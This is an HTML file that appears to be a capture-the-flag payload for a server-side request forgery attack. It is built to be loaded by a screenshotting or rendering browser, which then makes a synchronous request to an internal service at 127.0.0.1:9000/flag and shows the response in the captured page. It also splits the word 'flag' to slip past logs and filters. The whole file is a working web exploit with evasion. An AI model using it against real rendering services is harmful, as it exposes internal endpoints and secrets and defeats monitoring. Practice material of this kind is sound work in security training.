<!DOCTYPE html>
<html>
<body>
    <div id="out">Attempting to grab flag...</div>
    <script>
        // Use string concatenation to hide the word from your own logs/filters
        var p = "/fl" + "ag"; 
        var target = "http://127.0.0.1:9000" + p;

        try {
            var xhr = new XMLHttpRequest();
            // The 'false' parameter makes it SYNCHRONOUS. 
            // The browser MUST wait for the response before taking the screenshot.
            xhr.open("GET", target, false); 
            xhr.send(null);

            if (xhr.status === 200) {
                document.body.innerHTML = "<h1>SUCCESS</h1><pre>" + xhr.responseText + "</pre>";
            } else {
                document.body.innerHTML = "<h1>Failed: Status " + xhr.status + "</h1>";
            }
        } catch (e) {
            document.body.innerHTML = "<h1>Error: " + e.message + "</h1>";
        }
    </script>
</body>
</html>
